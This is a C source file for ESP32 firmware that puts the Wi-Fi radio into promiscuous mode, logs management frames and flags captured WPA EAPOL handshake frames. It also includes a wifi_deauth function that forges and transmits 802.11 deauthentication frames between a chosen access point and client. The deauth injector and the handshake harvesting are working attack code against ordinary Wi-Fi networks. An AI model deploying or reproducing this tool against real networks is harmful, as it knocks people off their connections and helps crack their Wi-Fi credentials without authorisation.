/* SPDX-License-Identifier: AGPL-3.0-or-later */
/* ESP32 2.4 GHz monitor + unprotected-management-frame injector. The raw SDR and normal Wi-Fi
 * driver share one radio: a Wi-Fi job is deliberately serialized against SDR capture/playback. */
#include "wifi_radio.h"
#include "ble_radio.h"
#include <ctype.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_log.h"

static bool initialized, active;
static uint8_t current_channel = 1;
static uint16_t tx_sequence = 1;
static struct wifi_line lines[12];
static volatile uint32_t next_sequence, dropped_lines;
static uint8_t write_slot;
static portMUX_TYPE line_lock = portMUX_INITIALIZER_UNLOCKED;

static int header_length(const uint8_t *f, int length)
{
  int n = 24;
  const uint16_t type = (f[0] >> 2) & 3;
  const uint16_t subtype = (f[0] >> 4) & 15;
  if (type != 2) return n;
  if (subtype & 8) n += 2;
  if ((f[1] & 3) == 3) n += 6;
  if (subtype == 8 && n + 2 < length) {
    const uint16_t order = ((uint16_t)f[n] << 8) | f[n + 1];
    if (order & 0x8000) n += 4;
  }
  return n;
}

static void wifi_rx(void *buf, wifi_promiscuous_pkt_type_t type)
{
  const wifi_promiscuous_pkt_t *packet = buf;
  int length = (int)packet->rx_ctrl.sig_len - 4;
  const uint8_t *f = packet->payload;
  if (!f || length < 24 || length > 512) return;
  const uint8_t subtype = (f[0] >> 4) & 15;
  bool eapol = false;
  if (type == WIFI_PKT_MGMT) {
    if (subtype != 0 && subtype != 1 && subtype != 5 && subtype != 8 && subtype != 11 && subtype != 12) return;
  } else if (type == WIFI_PKT_DATA) {
    int h = header_length(f, length);
    static const uint8_t snap[8] = {0xaa, 0xaa, 0xaa, 0x03, 0x00, 0x00, 0x88, 0x8e};
    eapol = h + 12 <= length && memcmp(f + h, snap, 8) == 0 && f[h + 9] == 3;
    if (!eapol) return;
  } else return;

  taskENTER_CRITICAL(&line_lock);
  struct wifi_line *line = &lines[write_slot];
  line->sequence = ++next_sequence;
  write_slot = (write_slot + 1) % (sizeof(lines) / sizeof(lines[0]));
  taskEXIT_CRITICAL(&line_lock);
  static const char hex[] = "0123456789abcdef";
  int n = snprintf(line->text, sizeof(line->text), "wifi %u %c%02x ", packet->rx_ctrl.channel ? packet->rx_ctrl.channel : current_channel,
                   type == WIFI_PKT_MGMT ? 'm' : 'd', subtype);
  for (int i = 0; i < 6; i++) n += snprintf(line->text + n, sizeof(line->text) - n, "%c%c%c", hex[f[10 + i] >> 4], hex[f[10 + i] & 15], i == 5 ? ' ' : ':');
  for (int i = 0; i < 6; i++) n += snprintf(line->text + n, sizeof(line->text) - n, "%c%c%c", hex[f[4 + i] >> 4], hex[f[4 + i] & 15], i == 5 ? ' ' : ':');
  n += snprintf(line->text + n, sizeof(line->text) - n, "%d %d %s", packet->rx_ctrl.rssi, length, eapol ? "eapol! " : "");
  for (int i = 0; i < length && n + 3 < (int)sizeof(line->text); i++) {
    line->text[n++] = hex[f[i] >> 4]; line->text[n++] = hex[f[i] & 15];
  }
  line->text[n++] = '\n'; line->text[n] = 0;
}

int wifi_radio_start(int channel)
{
  ble_radio_pause();
  esp_err_t rc = ESP_OK;
  if (!initialized) {
    if ((rc = esp_netif_init()) != ESP_OK && rc != ESP_ERR_INVALID_STATE) return -EIO;
    if ((rc = esp_event_loop_create_default()) != ESP_OK && rc != ESP_ERR_INVALID_STATE) return -EIO;
    wifi_init_config_t config = WIFI_INIT_CONFIG_DEFAULT();
    /* The raw SDR reserves three 64 KiB banks; this board has no PSRAM. Keep monitor-mode
     * allocations bounded and leave room for the Wi-Fi task/event queues after NimBLE starts. */
    config.static_rx_buf_num = 2;
    config.dynamic_rx_buf_num = 8;
    config.dynamic_tx_buf_num = 8;
    config.rx_mgmt_buf_type = 1;
    config.rx_mgmt_buf_num = 4;
    config.mgmt_sbuf_num = 8;
    config.ampdu_rx_enable = 0;
    config.ampdu_tx_enable = 0;
    config.nvs_enable = 0;
    if ((rc = esp_wifi_init(&config)) != ESP_OK) return -EIO;
    if ((rc = esp_wifi_set_storage(WIFI_STORAGE_RAM)) != ESP_OK) return -EIO;
    if ((rc = esp_wifi_set_mode(WIFI_MODE_STA)) != ESP_OK) return -EIO;
    if ((rc = esp_wifi_start()) != ESP_OK) return -EIO;
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(wifi_rx);
    initialized = true;
  }
  current_channel = channel;
  if ((rc = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE)) != ESP_OK) return -EINVAL;
  if ((rc = esp_wifi_set_promiscuous(true)) != ESP_OK) return -EIO;
  active = true;
  return 0;
}

bool wifi_line_next(struct wifi_line *line, uint32_t timeout_ms)
{
  static uint32_t last_sequence;
  if (!last_sequence) last_sequence = next_sequence;
  for (uint32_t waited = 0; waited < timeout_ms; waited += 5) {
    taskENTER_CRITICAL(&line_lock);
    const uint32_t latest = next_sequence;
    taskEXIT_CRITICAL(&line_lock);
    if (latest != last_sequence) {
      if (latest - last_sequence > 12) dropped_lines += latest - last_sequence - 12;
      *line = lines[last_sequence % 12]; last_sequence = line->sequence;
      return true;
    }
    vTaskDelay(pdMS_TO_TICKS(5));
  }
  return false;
}

int wifi_radio_harvest(int channel, uint32_t milliseconds)
{
  int rc = wifi_radio_start(channel);
  if (rc != 0) return rc;
  const int64_t end = esp_timer_get_time() + (int64_t)milliseconds * 1000;
  sdr_console_printf("EVT wifi,channel=%d,duration_ms=%lu\n", channel, (unsigned long)milliseconds);
  while (esp_timer_get_time() < end) {
    struct wifi_line line;
    if (wifi_line_next(&line, 50)) sdr_console_write(line.text, strlen(line.text));
    if (sdr_console_getc() == 3) break;
  }
  wifi_radio_stop();
  return 0;
}

int wifi_radio_scan(void)
{
  wifi_scan_config_t config = {.show_hidden = true, .scan_type = WIFI_SCAN_TYPE_ACTIVE, .scan_time = {.active = {.min = 100, .max = 200}}};
  if (esp_wifi_scan_start(&config, true) != ESP_OK) return -EIO;
  uint16_t count = 64;
  wifi_ap_record_t *records = calloc(count, sizeof(*records));
  if (!records) return -ENOMEM;
  if (esp_wifi_scan_get_ap_records(&count, records) != ESP_OK) { free(records); return -EIO; }
  for (uint16_t i = 0; i < count; i++) {
    const wifi_ap_record_t *a = &records[i];
    sdr_console_printf("EVT wifi_ap,%d,%02x:%02x:%02x:%02x:%02x:%02x,%d,%u,%s\n", a->primary,
      a->bssid[0], a->bssid[1], a->bssid[2], a->bssid[3], a->bssid[4], a->bssid[5], a->rssi, (unsigned)a->authmode, a->ssid);
  }
  free(records);
  return 0;
}

static bool parse_mac(const char *s, uint8_t out[6])
{
  unsigned v[6];
  return sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) == 6 && ({
    bool valid = true; for (int i = 0; i < 6; i++) { out[i] = v[i]; valid &= v[i] <= 255; } valid;
  });
}

int wifi_deauth(const char *ap, const char *client, unsigned count)
{
  uint8_t a[6], c[6];
  if (!parse_mac(ap, a) || !parse_mac(client, c)) return -EINVAL;
  if (!active) { const int rc = wifi_radio_start(current_channel); if (rc) return rc; }
  for (unsigned k = 0; k < count; k++) {
    for (unsigned direction = 0; direction < 2; direction++) {
      uint8_t f[26] = {0xc0, 0x00};
      memcpy(f + 4, direction ? a : c, 6); memcpy(f + 10, direction ? c : a, 6); memcpy(f + 16, a, 6);
      f[22] = tx_sequence & 255; f[23] = tx_sequence++ >> 8; f[24] = 2;
      const esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false);
      if (rc != ESP_OK) return -EIO;
      vTaskDelay(pdMS_TO_TICKS(5));
    }
  }
  return 0;
}

void wifi_radio_stop(void) { if (initialized) esp_wifi_set_promiscuous(false); }
void wifi_radio_cli(void) { (void)wifi_radio_harvest(current_channel, 60000); }
